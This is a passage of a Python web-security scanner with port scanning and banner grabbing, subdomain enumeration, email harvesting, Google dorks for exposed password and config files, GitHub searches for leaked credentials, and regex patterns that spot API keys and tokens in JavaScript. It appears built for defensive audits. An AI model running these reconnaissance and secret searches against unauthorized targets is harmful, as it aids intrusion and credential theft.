        import re as _re_dm
        _pol_m = _re_dm.search(r'\bp=(\w+)', _dmarc, _re_dm.IGNORECASE)
        _pol    = _pol_m.group(1).lower() if _pol_m else "none"
        _pct_m = _re_dm.search(r'\bpct=(\d+)', _dmarc, _re_dm.IGNORECASE)
        _pct   = int(_pct_m.group(1)) if _pct_m else 100
        _rua_m = _re_dm.search(r'\brua=([^;]+)', _dmarc, _re_dm.IGNORECASE)
        _rua   = _rua_m.group(1).strip() if _rua_m else None

        if _pol == "none":
            warn(f"DMARC policy is p=none — monitoring only, no emails blocked")
            add("email_security", {
                "check": "DMARC_policy_none", "domain": domain, "severity": "Medium",
                "title": f"DMARC Policy p=none — No Email Blocking",
                "description": "DMARC is configured but with p=none. Unauthenticated emails are still delivered — no protection against spoofing. Only good as a monitoring step.",
                "recommendation": "Upgrade DMARC policy to p=quarantine then p=reject after reviewing rua reports.",
                "evidence": f"DMARC record: {_dmarc[:200]}"})
        elif _pol == "quarantine":
            info(f"DMARC p=quarantine (pct={_pct}%) — unauthenticated email goes to spam")
            if _pct < 100:
                warn(f"DMARC pct={_pct}% — only {_pct}% of mail covered; increase to 100%")
        elif _pol == "reject":
            good(f"DMARC p=reject — maximum protection, unauthenticated email rejected")

        if not _rua:
            warn("DMARC has no rua= (reporting address) — you won't see SPF/DKIM failures")
            add("email_security", {
                "check": "DMARC_no_rua", "domain": domain, "severity": "Low",
                "title": "DMARC Missing rua= Reporting Address",
                "description": "No aggregate report address (rua=) in DMARC record. Without reports, you cannot monitor SPF/DKIM failures or detect spoofing attempts.",
                "recommendation": "Add rua=mailto:dmarc@yourdomain.com (or use a third-party DMARC reporting service).",
                "evidence": f"DMARC record: {_dmarc[:200]}"})

    _module_done("email_security")


# ═══ MODULE 2 — PORT SCANNER (v9.0: 150+ ports + banner grabbing) ═
def _grab_banner(host, port, timeout=2):
    """Attempt to grab service banner from open port."""
    banner_str = ""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        # Send generic probe for banner
        probes = {
            80:   b"HEAD / HTTP/1.0\r\nHost: " + host.encode() + b"\r\n\r\n",
            443:  b"HEAD / HTTP/1.0\r\nHost: " + host.encode() + b"\r\n\r\n",
            21:   None,  # FTP sends banner on connect
            22:   None,  # SSH sends banner on connect
            25:   None,  # SMTP sends banner on connect
            110:  None,  # POP3 sends banner on connect
            143:  None,  # IMAP sends banner on connect
        }
        probe = probes.get(port, b"HEAD / HTTP/1.0\r\n\r\n")
        if probe:
            s.send(probe)
        s.settimeout(1)
        raw = s.recv(512)
        banner_str = raw.decode("utf-8", errors="replace").strip()[:200]
        s.close()
    except Exception:
        pass
    return banner_str

def _scan_port(host, port):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.8)
        if s.connect_ex((host, port)) == 0:
            s.close()
            return port
        s.close()
    except Exception:
        pass
    return None

def _nmap_available():
    """Check if nmap binary is installed on the system."""
    import subprocess, shutil
    return shutil.which("nmap") is not None

def _nmap_scan(domain):
    """Run nmap -sV --open scan and return parsed results."""
    import subprocess, xml.etree.ElementTree as ET
    try:
        result = subprocess.run(
            ["nmap", "-sV", "--open", "-T4", "-p", "21,22,23,25,53,80,110,143,443,445,3306,3389,5432,6379,8080,8443,27017",
             "--script", "banner", "-oX", "-", domain],
            capture_output=True, text=True, timeout=120
        )
        if result.returncode != 0 or not result.stdout.strip():
            return []
        root = ET.fromstring(result.stdout)
        findings = []
        for host in root.findall(".//host"):
            for port_el in host.findall(".//port"):
                state = port_el.find("state")
                if state is None or state.get("state") != "open":
                    continue
                portid = port_el.get("portid", "?")
                proto  = port_el.get("protocol", "tcp")
                svc    = port_el.find("service")
                svc_name    = svc.get("name", "unknown")  if svc is not None else "unknown"
                svc_product = svc.get("product", "")      if svc is not None else ""
                svc_version = svc.get("version", "")      if svc is not None else ""
                svc_info    = f"{svc_product} {svc_version}".strip()
                findings.append({
                    "port": int(portid), "proto": proto,
                    "service": svc_name,
                    "version": svc_info or "unknown",
                })
        return findings
    except Exception as e:
        info(f"Nmap error: {e}")
        return []

def port_scan(domain):
    if _module_skip("ports"): info("Skipping port scan (already done)"); return []
    section("MODULE 2 — PORT SCANNER","🔍")
    # ── Nmap integration: use nmap -sV if installed, else fallback to socket scan ──
    if _nmap_available():
        info("Nmap detected — using nmap -sV for accurate service fingerprinting")
        _nmap_res = _nmap_scan(domain)
        if _nmap_res:
            _dangerous_ports = {21:"FTP",22:"SSH",23:"Telnet",3306:"MySQL",5432:"PostgreSQL",
                                 6379:"Redis",27017:"MongoDB",3389:"RDP",445:"SMB",25:"SMTP"}
            for _nr in _nmap_res:
                _sev = "Info"
                if _nr["port"] in _dangerous_ports:
                    _sev = "Medium"
                    if _nr["port"] in (23, 3389, 6379, 27017): _sev = "High"
                good(f"[NMAP] Open {_nr['port']}/{_nr['proto']} — {_nr['service']} {_nr['version']}")
                add("ports", {"port": _nr["port"], "service": _nr["service"],
                    "version": _nr["version"], "severity": _sev,
                    "title": f"Open Port {_nr['port']} — {_nr['service']}",
                    "description": f"Nmap detected open port {_nr['port']}/{_nr['proto']} "
                                   f"running {_nr['service']} {_nr['version']}",
                    "recommendation": "Close unnecessary ports. Apply firewall rules. Keep services patched."})
            _module_done("ports"); return []
        else:
            info("Nmap returned no results — falling back to Python socket scan")
    else:
        info("Nmap not found — using built-in socket scanner (install nmap for better results)")
    info(f"Scanning {len(PORTS_TOP)} ports on {domain} (v9.0: banner grabbing enabled)...")
    open_ports = []
    total = len(PORTS_TOP); done = 0
    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futs = {ex.submit(_scan_port, domain, p): p for p in PORTS_TOP}
        for f in as_completed(futs):
            done += 1; progress(done, total, f"port {futs[f]}")
            r = f.result()
            if r: open_ports.append(r)
    sys.stdout.write("\n"); open_ports.sort()

    if open_ports:
        good(f"Found {len(open_ports)} open port(s) — grabbing banners...")
        for p in open_ports:
            banner_txt = _grab_banner(domain, p)
            risk = PORT_RISK.get(p)
            banner_info = f" | Banner: {banner_txt[:80]}" if banner_txt else ""
            if risk:
                svc, sev, note = risk
                vuln(f"Port {p:5d}  [{svc}]  {note}{banner_info}", sev)
                desc = f"Port {p} ({svc}) is open. {note}"
                if banner_txt:
                    desc += f" Service banner: '{banner_txt[:200]}'"
                add("ports", {"port": p, "service": svc, "severity": sev,
                    "banner": banner_txt,
                    "title": f"Open Port {p} ({svc})",
                    "description": desc,
                    "recommendation": f"If not needed, close port {p} in your firewall rules. If needed, restrict access and keep the service updated."})
            else:
                svc = "Unknown"
                # Try to identify from banner
                if banner_txt:
                    bl = banner_txt.lower()
                    if "ssh" in bl: svc = "SSH-like"
                    elif "http" in bl: svc = "HTTP-like"
                    elif "ftp" in bl: svc = "FTP-like"
                    elif "smtp" in bl: svc = "SMTP-like"
                info(f"Port {p:5d}  [{svc}]{banner_info}")
                add("ports", {"port": p, "service": svc, "severity": "Low",
                    "banner": banner_txt,
                    "title": f"Open Port {p} ({svc})",
                    "description": f"Port {p} is open. Service: {svc}. {banner_txt[:100] if banner_txt else 'No banner retrieved.'}",
                    "recommendation": "Identify the service, verify it is authorized, and ensure it is secured."})
    else:
        info("No open ports found in scanned range")
    _module_done("ports")
    return open_ports

# ═══ MODULE 3 — SUBDOMAIN ENUM ═══════════════════════════════════
SUBS_DEFAULT = [
    "www","mail","remote","blog","webmail","server","ns1","ns2","smtp","secure",
    "vpn","m","shop","ftp","mail2","test","portal","api","admin","dev","staging",
    "app","web","cdn","static","assets","img","images","beta","support","help",
    "login","dashboard","panel","backend","mobile","cloud","download","media",
    "docs","wiki","status","monitor","db","database","mysql","phpmyadmin",
    "cpanel","whm","plesk","ssl","git","svn","jenkins","jira","confluence",
    "mx","smtp2","pop","pop3","imap","exchange","autodiscover","autoconfig",
]

def subdomain_enum(domain, wordlist=None):
    if _module_skip("subdomains"): info("Skipping subdomain enum (already done)"); return []
    section("MODULE 3 — SUBDOMAIN ENUMERATION","🔎")
    words = SUBS_DEFAULT[:]
    if wordlist and os.path.exists(wordlist):
        try:
            with open(wordlist) as f:
                words = [l.strip() for l in f if l.strip()]
        except Exception: pass

    found = []; _found = set(); total = len(words); done = 0
    def _chk(sub):
        h = f"{sub}.{domain}"
        try: socket.gethostbyname(h); return h
        except Exception: return None

    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futs = {ex.submit(_chk, w): w for w in words}
        for f in as_completed(futs):
            done += 1; progress(done, total, futs[f])
            r = f.result()
            if r and r not in _found:
                _found.add(r); found.append(r)
    sys.stdout.write("\n")

    info("Checking crt.sh certificate transparency...")
    try:
        cr = rget(f"https://crt.sh/?q=%.{domain}&output=json", timeout=15)
        for entry in cr.json():
            for name in entry.get("name_value","").split("\n"):
                name = name.strip().lstrip("*.")
                if name.endswith(domain) and name not in _found:
                    _found.add(name); found.append(name)
    except Exception: warn("crt.sh lookup failed")

    found.sort()
    if found:
        good(f"Found {len(found)} subdomain(s):")
        for s in found:
            info(f"  → {s}")
            add("subdomains", {"subdomain": s, "severity": "Info",
                "title": f"Subdomain Found: {s}",
                "description": f"Active subdomain: {s}. Each subdomain is a separate potential attack surface.",
                "recommendation": "Review all subdomains. Disable unused ones. Apply consistent security policies across all."})
    else:
        info("No subdomains found")
    _module_done("subdomains")
    return found

# ═══ OSINT MODULE 48 — EMAIL HARVEST ════════════════════════════════
def osint_email_harvest(domain):
    if _module_skip("osint_email"): info("Skipping OSINT Email (already done)"); return
    section("OSINT MODULE 48 — EMAIL HARVEST","📧")

    emails = set()

    # 1. crt.sh — SSL certificate transparency logs often contain email addresses
    try:
        r = rget(f"https://crt.sh/?q=%.{domain}&output=json", timeout=10)
        if r.status_code == 200:
            for entry in r.json()[:200]:
                name = entry.get("name_value","")
                for part in name.split("\n"):
                    part = part.strip()
                    if "@" in part and domain in part and " " not in part:
                        emails.add(part.lower())
    except Exception: pass

    # 2. security.txt — official contact disclosure
    for path in ["/.well-known/security.txt", "/security.txt"]:
        try:
            r = rget(f"https://{domain}{path}", timeout=5)
            if r.status_code == 200:
                for line in r.text.splitlines():
                    line = line.strip()
                    if line.lower().startswith("contact:") and "@" in line:
                        email = line.split(":", 1)[1].strip()
                        if "@" in email:
                            emails.add(email.lower())
                            good(f"security.txt contact: {email}")
        except Exception: pass

    # 3. HTML source — mailto: links on homepage
    try:
        r = rget(f"https://{domain}", timeout=TIMEOUT)
        found_mailto = re.findall(r'mailto:([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})', r.text)
        for em in found_mailto:
            if domain in em or True:   # collect any exposed email
                emails.add(em.lower())
    except Exception: pass

    # 4. robots.txt — sometimes has webmaster email in comments
    try:
        r = rget(f"https://{domain}/robots.txt", timeout=5)
        if r.status_code == 200:
            found_rb = re.findall(r'[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}', r.text)
            for em in found_rb:
                emails.add(em.lower())
    except Exception: pass

    if emails:
        for em in sorted(emails):
            good(f"Email found: {em}")
        add("osint_email", {
            "severity": "Info",
            "title": f"Email Addresses Harvested ({len(emails)} found)",
            "description": f"Publicly exposed email addresses for {domain}: {', '.join(sorted(emails))}",
            "recommendation": "Avoid exposing internal emails in certificates, source code, and robots.txt. Use role-based emails (security@, abuse@) only where required.",
            "emails": sorted(emails),
        })
    else:
        good("No email addresses found in public sources")
    _module_done("osint_email")


# ═══ OSINT MODULE 49 — DNS INTELLIGENCE ═════════════════════════════
def osint_dns_intel(domain):
    if _module_skip("osint_dns"): info("Skipping OSINT DNS Intel (already done)"); return
    section("OSINT MODULE 49 — DNS INTELLIGENCE","🔎")
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — no DNS domain to query, skipping")
        _module_done("osint_dns"); return

    findings = []

    def _dns_txt(name):
        """Return list of TXT record strings for a domain name."""
        try:
            import dns.resolver as _dr
            answers = _dr.resolve(name, "TXT")
            return [b.decode() for rdata in answers for b in rdata.strings]
        except Exception:
            try:
                # Fallback: use socket-based query via system DNS
                result = subprocess.run(
                    ["dig", "+short", "TXT", name],
                    capture_output=True, text=True, timeout=5)
                return [l.strip().strip('"') for l in result.stdout.splitlines() if l.strip()]
            except Exception:
                return []

    # SPF check
    spf_records = [r for r in _dns_txt(domain) if r.lower().startswith("v=spf1")]
    if not spf_records:
        warn("SPF record MISSING — email spoofing possible")
        findings.append({
            "severity": "High",
            "title": "Missing SPF Record — Email Spoofing Risk",
            "description": f"No SPF TXT record found for {domain}. Attackers can send spoofed emails appearing to come from @{domain}.",
            "recommendation": "Add SPF record: 'v=spf1 include:_spf.yourmailprovider.com ~all'",
        })
    else:
        good(f"SPF found: {spf_records[0][:80]}")
        spf_val = spf_records[0]
        if spf_val.strip().endswith("+all"):
            vuln("SPF ends with +all — allows ANYONE to send as this domain!", "Critical")
            findings.append({
                "severity": "Critical",
                "title": "SPF +all — Unrestricted Email Spoofing Allowed",
                "description": f"SPF record ends with '+all' which explicitly permits any server to send email as @{domain}.",
                "recommendation": "Change '+all' to '-all' (hard fail) or '~all' (soft fail).",
            })

    # DMARC check
    dmarc_records = [r for r in _dns_txt(f"_dmarc.{domain}") if "v=dmarc1" in r.lower()]
    if not dmarc_records:
        warn("DMARC record MISSING — phishing risk")
        findings.append({
            "severity": "High",
            "title": "Missing DMARC Record — Phishing Risk",
            "description": f"No DMARC record at _dmarc.{domain}. Without DMARC, spoofed emails may reach inboxes and are not reported.",
            "recommendation": "Add DMARC: 'v=DMARC1; p=reject; rua=mailto:dmarc@yourdomain.com'",
        })
    else:
        good(f"DMARC found: {dmarc_records[0][:80]}")
        if "p=none" in dmarc_records[0].lower():
            warn("DMARC policy is p=none — monitoring only, no enforcement")
            findings.append({
                "severity": "Medium",
                "title": "DMARC Policy p=none — Not Enforced",
                "description": "DMARC exists but policy is 'none' — spoofed emails still reach recipients, only reported.",
                "recommendation": "Upgrade to p=quarantine or p=reject after reviewing DMARC reports.",
            })

    # MX records
    try:
        mx_raw = subprocess.run(["dig", "+short", "MX", domain],
                                capture_output=True, text=True, timeout=5).stdout.strip()
        if mx_raw:
            good(f"MX records: {mx_raw[:120]}")
            if any(x in mx_raw.lower() for x in ["google","gmail","outlook","microsoft","sendgrid","mailgun"]):
                info(f"Mail provider: third-party (from MX records)")
        else:
            info("No MX records found")
    except Exception: pass

    # DKIM check (common selectors)
    dkim_found = False
    for selector in ["default","google","mail","smtp","k1","s1","s2","dkim","key1"]:
        txt = _dns_txt(f"{selector}._domainkey.{domain}")
        if txt:
            good(f"DKIM found (selector={selector}): {str(txt[0])[:60]}")
            dkim_found = True
            break
    if not dkim_found:
        warn("DKIM not found on common selectors — email authenticity not guaranteed")
        findings.append({
            "severity": "Low",
            "title": "DKIM Not Detected on Common Selectors",
            "description": f"No DKIM record found on common selectors for {domain}. Email signing may not be configured.",
            "recommendation": "Configure DKIM signing on your mail server and publish the public key as a TXT record.",
        })

    for f in findings:
        add("osint_dns", f)
    if not findings:
        good("DNS security (SPF/DMARC/DKIM) looks properly configured")
    _module_done("osint_dns")


# ═══ OSINT MODULE 50 — GOOGLE DORK GENERATOR ═════════════════════
def osint_google_dorks(url, domain):
    if _module_skip("osint_dorks"): info("Skipping OSINT Dorks (already done)"); return
    section("OSINT MODULE 50 — GOOGLE DORK GENERATOR","🔍")
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — search-engine dorks need a real domain, skipping")
        _module_done("osint_dorks"); return

    dorks = [
        # Sensitive files
        f'site:{domain} filetype:env OR filetype:config OR filetype:cfg',
        f'site:{domain} filetype:sql OR filetype:bak OR filetype:backup',
        f'site:{domain} filetype:log OR filetype:txt inurl:password',
        f'site:{domain} filetype:xml OR filetype:json inurl:config',
        # Admin panels
        f'site:{domain} inurl:admin OR inurl:login OR inurl:dashboard',
        f'site:{domain} inurl:wp-admin OR inurl:administrator OR inurl:manage',
        f'site:{domain} inurl:phpmyadmin OR inurl:cpanel OR inurl:webmail',
        # Exposed files
        f'site:{domain} intitle:"index of" OR intitle:"directory listing"',
        f'site:{domain} intitle:"phpinfo" OR inurl:phpinfo.php',
        f'site:{domain} inurl:.git OR inurl:.svn OR inurl:.env',
        # API & debug
        f'site:{domain} inurl:api OR inurl:swagger OR inurl:graphql',
        f'site:{domain} inurl:debug OR inurl:test OR inurl:dev',
        # Error pages (info disclosure)
        f'site:{domain} intext:"sql syntax" OR intext:"mysql_fetch"',
        f'site:{domain} intext:"Warning: include" OR intext:"Fatal error"',
        # Sensitive documents
        f'site:{domain} filetype:pdf OR filetype:doc OR filetype:xls inurl:confidential',
        f'site:{domain} intext:"password" OR intext:"username" filetype:txt',
    ]

    info(f"Generated {len(dorks)} Google dorks for {domain}")
    for d in dorks:
        good(f"Dork: {d}")

    add("osint_dorks", {
        "severity": "Info",
        "title": f"Google Dorks Generated — {len(dorks)} Queries",
        "description": f"Use these dorks manually in Google to find exposed files, admin panels, and sensitive paths indexed for {domain}.",
        "recommendation": "Review search engine-indexed content. Use robots.txt and X-Robots-Tag to restrict indexing of sensitive paths. Request removal of sensitive indexed content via Google Search Console.",
        "dorks": dorks,
    })
    _module_done("osint_dorks")


# ═══ OSINT MODULE 51 — DATA BREACH CHECK ═════════════════════════
def osint_breach_check(domain):
    if _module_skip("osint_breach"): info("Skipping OSINT Breach (already done)"); return
    section("OSINT MODULE 51 — DATA BREACH CHECK","💥")
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — no email domain to check for breaches, skipping")
        _module_done("osint_breach"); return

    # HIBP domain breach check (free, no API key required for domain search)
    try:
        r = rget(
            f"https://haveibeenpwned.com/api/v3/breacheddomain/{domain}",
            timeout=10,
        )
        if r.status_code == 200:
            breaches = r.json() if r.headers.get("content-type","").startswith("application/json") else []
            if isinstance(breaches, list) and breaches:
                vuln(f"Domain found in {len(breaches)} data breach(es)!", "High")
                for b in breaches[:5]:
                    if isinstance(b, dict):
                        good(f"Breach: {b.get('Name','?')} ({b.get('BreachDate','?')}) — {b.get('DataClasses',[])}".replace("[","").replace("]",""))
                add("osint_breach", {
                    "severity": "High",
                    "title": f"Domain Found in {len(breaches)} Data Breach(es)",
                    "description": f"{domain} has been found in public data breach databases. Exposed data may include passwords, emails, and personal information still in active use.",
                    "recommendation": "Force password resets for all accounts. Enable MFA. Monitor for credential stuffing attempts on login endpoints.",
                    "breaches": [b.get("Name","?") if isinstance(b, dict) else str(b) for b in breaches[:10]],
                })
                return
        elif r.status_code == 404:
            good(f"Domain not found in HIBP breach database")
        elif r.status_code == 429:
            warn("HIBP rate limited — try again in 60s")
        else:
            info(f"HIBP returned HTTP {r.status_code}")
    except Exception as e:
        info(f"Breach check unavailable: {e}")

    # Paste check — look for domain mentions in public pastes (Pastebin etc.)
    try:
        r2 = rget(f"https://psbdmp.cc/api/search/{domain}", timeout=8)
        if r2.status_code == 200:
            data = r2.json()
            if isinstance(data, dict):
                count = data.get("count", 0)
                if count and int(count) > 0:
                    warn(f"Domain found in {count} public paste(s) — may contain leaked data")
                    add("osint_breach", {
                        "severity": "Medium",
                        "title": f"Domain Found in {count} Public Paste(s)",
                        "description": f"{domain} appears in {count} public paste entries. This may indicate leaked credentials, internal data, or configuration details.",
                        "recommendation": "Review exposed pastes. Monitor paste sites for domain leaks using automated alerts.",
                    })
                else:
                    good("Domain not found in public pastes")
    except Exception: pass

    _module_done("osint_breach")


# ═══ OSINT MODULE 52 — GITHUB EXPOSURE ═══════════════════════════
def osint_github_exposure(domain):
    if _module_skip("osint_github"): info("Skipping OSINT GitHub (already done)"); return
    section("OSINT MODULE 52 — GITHUB EXPOSURE","🐙")
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — GitHub exposure search needs a real domain, skipping")
        _module_done("osint_github"); return

    # GitHub code search API (unauthenticated — 10 req/min, sufficient for a few queries)
    GITHUB_QUERIES = [
        f'"{domain}" password',
        f'"{domain}" api_key OR secret_key OR api_secret',
        f'"{domain}" .env',
        f'"{domain}" db_password OR database_password',
    ]

    exposed_items = []
    for query in GITHUB_QUERIES:
        try:
            resp = _sess.get(
                "https://api.github.com/search/code",
                params={"q": query, "per_page": 5},
                headers={"Accept": "application/vnd.github+json",
                         "User-Agent": UA},
                timeout=10,
            )
            if resp.status_code == 200:
                items = resp.json().get("items", [])
                for item in items:
                    repo = item.get("repository", {}).get("full_name", "?")
                    file_path = item.get("path", "?")
                    html_url = item.get("html_url", "")
                    exposed_items.append({"repo": repo, "file": file_path, "url": html_url, "query": query})
                    vuln(f"GitHub exposure: {repo}/{file_path}", "Critical")
            elif resp.status_code == 403:
                warn("GitHub API rate limit reached — try with token: export GITHUB_TOKEN=...")
                break
            elif resp.status_code == 422:
                info(f"GitHub search skipped for query (validation error)")
            time.sleep(0.5)   # respect GitHub rate limit
        except Exception: pass

    if exposed_items:
        add("osint_github", {
            "severity": "Critical",
            "title": f"Sensitive Data Exposed on GitHub ({len(exposed_items)} result(s))",
            "description": f"Public GitHub repositories contain files referencing {domain} with potentially sensitive data (passwords, API keys, .env files).",
            "recommendation": "Immediately rotate any exposed credentials. Remove sensitive files from repos using git history rewrite (BFG Repo Cleaner). Set repos to private. Use GitHub Secret Scanning alerts.",
            "items": [f"{i['repo']}/{i['file']}" for i in exposed_items[:10]],
        })
    else:
        good("No obvious GitHub exposure found (unauthenticated search — limited coverage)")
    _module_done("osint_github")


# ═══ OSINT MODULE 53 — JS FILE SECRETS ══════════════════════════
def osint_js_secrets(url):
    if _module_skip("osint_js"): info("Skipping OSINT JS Secrets (already done)"); return
    section("OSINT MODULE 53 — JAVASCRIPT SECRETS SCAN","📜")

    # Patterns that commonly indicate secrets in JS
    SECRET_PATTERNS = [
        (r'api[_\-]?key\s*[=:]\s*["\']([A-Za-z0-9\-_]{16,})["\']',      "API Key"),
        (r'secret[_\-]?key\s*[=:]\s*["\']([A-Za-z0-9\-_]{16,})["\']',   "Secret Key"),
        (r'access[_\-]?token\s*[=:]\s*["\']([A-Za-z0-9\-_]{16,})["\']', "Access Token"),
        (r'auth[_\-]?token\s*[=:]\s*["\']([A-Za-z0-9\-_]{16,})["\']',   "Auth Token"),
        (r'password\s*[=:]\s*["\']([^"\']{6,})["\']',                     "Hardcoded Password"),
        (r'db[_\-]?pass(?:word)?\s*[=:]\s*["\']([^"\']{4,})["\']',       "DB Password"),
        (r'(AKIA[0-9A-Z]{16})',                                            "AWS Access Key"),
        (r'(AIza[0-9A-Za-z\-_]{35})',                                     "Google API Key"),
        (r'(ghp_[A-Za-z0-9]{36})',                                        "GitHub Token"),
        (r'(sk-[A-Za-z0-9]{32,})',                                        "OpenAI Key"),
        (r'(xox[baprs]-[A-Za-z0-9\-]+)',                                  "Slack Token"),
        (r'(https?://[a-zA-Z0-9]+:[a-zA-Z0-9]+@)',                        "Credentials in URL"),
    ]

    # Endpoint patterns for API discovery
    ENDPOINT_PATTERNS = [
        r'["\'](/api/v[0-9]/[a-zA-Z0-9_/\-]+)["\']',
        r'["\'](/[a-zA-Z0-9_]+/[a-zA-Z0-9_]+\.php)["\']',
        r'fetch\(["\'](/[a-zA-Z0-9_/\-]+)["\']',
        r'axios\.[a-z]+\(["\'](/[a-zA-Z0-9_/\-]+)["\']',
    ]

    # Collect JS file URLs from main page
    js_urls = set()
    try:
        r = rget(url, timeout=TIMEOUT)
        # Find <script src="..."> tags
        for m in re.finditer(r'<script[^>]+src=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', r.text, re.I):
            src = m.group(1)
            if src.startswith("http"):
                js_urls.add(src)
            elif src.startswith("//"):
                js_urls.add("https:" + src)
            else:
                parsed_url = urlparse(url)
                base = f"{parsed_url.scheme}://{parsed_url.netloc}"
                js_urls.add(urljoin(base, src))
        # Also look for webpack chunks, bundle files
        for m in re.finditer(r'["\']([/][a-zA-Z0-9_/.\-]+(?:chunk|bundle|main|app)[^"\']*\.js)["\']', r.text, re.I):
            parsed_url = urlparse(url)
            base = f"{parsed_url.scheme}://{parsed_url.netloc}"
            js_urls.add(urljoin(base, m.group(1)))
    except Exception: pass

    info(f"Found {len(js_urls)} JS files to scan")
    if not js_urls:
        good("No JS files found to scan")
        _module_done("osint_js"); return

    all_secrets = []
    all_endpoints = set()

    def _scan_js(js_url):
        try:
            rj = rget(js_url, timeout=TIMEOUT)
            if rj.status_code != 200: return
            content = rj.text
            # Size guard — skip huge minified bundles (>500KB)
            if len(content) > 500_000:
                content = content[:500_000]
            # Secret scan
            for pattern, label in SECRET_PATTERNS:
                for match in re.finditer(pattern, content, re.I):
                    val = match.group(1) if match.lastindex else match.group(0)
                    # Filter obvious test/placeholder values
                    if val.lower() in ("your_api_key","placeholder","example","undefined","null","xxxx","changeme"):
                        continue
                    with _lock:
                        all_secrets.append({"type": label, "value": val[:60], "file": js_url})
                    vuln(f"JS Secret [{label}] in {js_url.split('/')[-1]}: {val[:40]}...", "Critical")
            # Endpoint discovery
            for ep_pat in ENDPOINT_PATTERNS:
                for match in re.finditer(ep_pat, content):
                    ep = match.group(1)
                    if len(ep) > 3:
                        with _lock:
                            all_endpoints.add(ep)
        except Exception: pass

    with ThreadPoolExecutor(max_workers=min(len(js_urls), 8)) as ex:
        futs = [ex.submit(_scan_js, j) for j in list(js_urls)[:20]]
        for f in as_completed(futs): _pass(f)

    if all_secrets:
        add("osint_js", {
            "severity": "Critical",
            "title": f"Secrets Found in JavaScript Files ({len(all_secrets)} item(s))",
            "description": f"{len(all_secrets)} potential secret(s) detected in publicly loaded JS files: {', '.join(set(s['type'] for s in all_secrets))}.",
            "recommendation": "Never hardcode secrets in client-side JavaScript. Use environment variables server-side. Rotate all exposed credentials immediately. Implement secret scanning in CI/CD pipeline.",
            "secrets": [f"{s['type']}: {s['value']}" for s in all_secrets[:10]],
        })
    else:
        good("No obvious secrets found in JS files")

    if all_endpoints:
        info(f"JS API endpoints discovered: {len(all_endpoints)}")
        add("osint_js", {
            "severity": "Info",
            "title": f"API Endpoints Discovered in JavaScript ({len(all_endpoints)} path(s))",
            "description": f"JavaScript analysis revealed {len(all_endpoints)} internal API endpoint path(s).",
            "recommendation": "Ensure all discovered API endpoints require authentication and have proper authorization checks.",
            "endpoints": sorted(all_endpoints)[:30],
        })
    _module_done("osint_js")


# ═══ MODULE 4 — SECURITY HEADERS (v9.0: +3 headers: COOP, COEP, NEL) ═
def check_headers(url, out_dir="./reports"):
    if _module_skip("headers"): info("Skipping headers (already done)"); return
    section("MODULE 4 — SECURITY HEADERS","🔒")
    REQUIRED = {
        "strict-transport-security":{
            "sev":"High","title":"Missing HSTS Header",
            "desc":"HTTP Strict Transport Security (HSTS) is not set. Without this, browsers may allow unencrypted HTTP connections, exposing users to man-in-the-middle attacks.",
            "fix":"Add: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload\nNginx: add_header Strict-Transport-Security \"max-age=31536000; includeSubDomains; preload\" always;\nApache: Header always set Strict-Transport-Security \"max-age=31536000; includeSubDomains; preload\""},
        "content-security-policy":{
            "sev":"High","title":"Missing Content Security Policy (CSP)",
            "desc":"No CSP found. CSP prevents Cross-Site Scripting (XSS) attacks by controlling which resources the browser can load.",
            "fix":"Add a Content-Security-Policy header appropriate for your application.\nNginx: add_header Content-Security-Policy \"default-src 'self'; script-src 'self'; object-src 'none'\" always;\nApache: Header always set Content-Security-Policy \"default-src 'self'; script-src 'self'; object-src 'none'\""},
        "x-frame-options":{
            "sev":"Medium","title":"Missing X-Frame-Options Header",
            "desc":"This site can be embedded in iframes on other websites, enabling clickjacking attacks.",
            "fix":"Add: X-Frame-Options: DENY or X-Frame-Options: SAMEORIGIN\nNginx: add_header X-Frame-Options \"DENY\" always;\nApache: Header always set X-Frame-Options \"DENY\"\nModern: use CSP frame-ancestors instead — add_header Content-Security-Policy \"frame-ancestors 'none'\" always;"},
        "x-content-type-options":{
            "sev":"Low","title":"Missing X-Content-Type-Options Header",
            "desc":"Without this, browsers may guess the content type, leading to MIME-type confusion attacks.",
            "fix":"Add: X-Content-Type-Options: nosniff\nNginx: add_header X-Content-Type-Options \"nosniff\" always;\nApache: Header always set X-Content-Type-Options \"nosniff\""},
        "referrer-policy":{
            "sev":"Low","title":"Missing Referrer-Policy Header",
            "desc":"Without Referrer-Policy, sensitive URL data may be leaked to third-party sites when users click links.",
            "fix":"Add: Referrer-Policy: strict-origin-when-cross-origin\nNginx: add_header Referrer-Policy \"strict-origin-when-cross-origin\" always;\nApache: Header always set Referrer-Policy \"strict-origin-when-cross-origin\""},
        "permissions-policy":{
            "sev":"Low","title":"Missing Permissions-Policy Header",
            "desc":"Without Permissions-Policy, the browser may grant access to sensitive APIs (camera, microphone, geolocation) to embedded third-party content.",
            "fix":"Add: Permissions-Policy: camera=(), microphone=(), geolocation=()"},
        # v9.0 additions
        "cross-origin-opener-policy":{
            "sev":"Low","title":"Missing Cross-Origin-Opener-Policy (COOP) Header",
            "desc":"Without COOP, malicious pop-ups can access your window object and potentially steal information or perform cross-origin attacks via shared browsing context.",
            "fix":"Add: Cross-Origin-Opener-Policy: same-origin"},
        "cross-origin-embedder-policy":{
            "sev":"Low","title":"Missing Cross-Origin-Embedder-Policy (COEP) Header",
            "desc":"Without COEP, your page cannot enable cross-origin isolation, preventing access to powerful features like SharedArrayBuffer while remaining vulnerable to Spectre-based attacks.",
            "fix":"Add: Cross-Origin-Embedder-Policy: require-corp"},
        "nel":{
            "sev":"Info","title":"Network Error Logging (NEL) Not Configured",
            "desc":"NEL allows browsers to report network errors to a server. Its absence means you have no visibility into client-side network failures or potential attacks causing connection errors.",
            "fix":"Add: NEL: {\"report_to\":\"default\",\"max_age\":86400} and configure a Report-To endpoint."},
